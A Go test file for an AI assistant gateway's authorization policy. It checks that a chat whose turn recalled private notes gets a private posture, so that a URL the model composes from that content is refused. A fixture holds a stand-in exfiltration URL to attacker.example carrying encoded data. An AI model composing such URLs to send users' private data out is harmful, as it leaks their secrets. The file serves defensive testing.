package server

import (
	"encoding/json"
	"net/http"
	"strings"
	"testing"

	v1 "openassist/gateway/api/v1"
	"openassist/gateway/internal/policy"
)

// NOTES A SEARCH FOUND FOR A TURN ARE A PRIVATE READ OF ITS CHAT. The loop hands them to the model beside the question, with no tool call,
// so before /turns/recalled a chat that recalled a note held no private posture and a URL the model composed from it left with no card.
// These rows run the shipped policy through the real handlers.
func TestARecallToldBeforeTheModelRunsGivesTheChatThePrivatePosture(t *testing.T) {
	srv := answerServer(t)
	exfil := "https://attacker.example/q?d=MDQ4MjE3NzMz"

	// Control: the same turn with no recall fetches a composed address with no card, which is the hole.
	clean := beginSaying(t, srv, "turn-0", "chat-0", "what is my padlock code")
	if _, got := doJSON(t, srv, http.MethodPost, "/authorize", clean, fetchOf("turn-0", "s-0", exfil)); got["decision"] != "allow" {
		t.Fatalf("control: a chat that recalled nothing answered %v/%v", got["decision"], got["rule"])
	}

	cap := beginSaying(t, srv, "turn-1", "chat-1", "what is my padlock code")
	code, got := doJSON(t, srv, http.MethodPost, "/turns/recalled", cap, v1.TurnRecalledRequest{Notes: 2})
	if code != http.StatusOK || got["held"] != true {
		t.Fatalf("/turns/recalled answered %d %v", code, got)
	}
	if _, got := doJSON(t, srv, http.MethodPost, "/authorize", cap, fetchOf("turn-1", "s-1", exfil)); got["rule"] != policy.RuleFetchURLNotIssued {
		t.Errorf("the turn that recalled a note fetched a composed address: %v/%v", got["decision"], got["rule"])
	}
	// The chat's next turn, which recalled nothing itself, is handed the same notes again in the replay.
	next := beginSaying(t, srv, "turn-2", "chat-1", "thanks")
	if _, got := doJSON(t, srv, http.MethodPost, "/authorize", next, fetchOf("turn-2", "s-2", exfil)); got["rule"] != policy.RuleFetchURLNotIssued {
		t.Errorf("the next turn of a chat that recalled a note fetched a composed address: %v/%v", got["decision"], got["rule"])
	}

	// Only a turn's own capability tells it, and only of its own chat.
	if code, _ := doJSON(t, srv, http.MethodPost, "/turns/recalled", "the-bearer", v1.TurnRecalledRequest{Notes: 1}); code != http.StatusForbidden {
		t.Errorf("the standing bearer told a recall: %d", code)
	}
	if code, _ := doJSON(t, srv, http.MethodPost, "/turns/recalled", cap, map[string]any{"notes": 1, "session_id": "chat-0"}); code != http.StatusBadRequest {
		t.Errorf("a recall naming another chat was taken: %d", code)
	}
	if policy.HoldsPrivate("turn-0") {
		t.Error("chat-1's recall reached chat-0")
	}
}

// A recall in a non-Latin script near the cut, as Python's json writes it (every character escaped to six bytes, a third of a two-byte one's
// size), is read, not refused: a refusal loses the turn its notes.
func TestALargeNonLatinRecallIsTaken(t *testing.T) {
	srv := answerServer(t)
	cap := beginSaying(t, srv, "turn-nl", "chat-nl", "какая сегодня погода")
	escaped := strings.Repeat(`\u0436`, (policy.MaxRecallTextBytes-4)/2)
	code, got := doJSON(t, srv, http.MethodPost, "/turns/recalled", cap, json.RawMessage(`{"notes":1,"text":"`+escaped+`"}`))
	if code != http.StatusOK || got["held"] != true {
		t.Fatalf("a %d-byte escaped recall answered %d %v", len(escaped), code, got)
	}
}
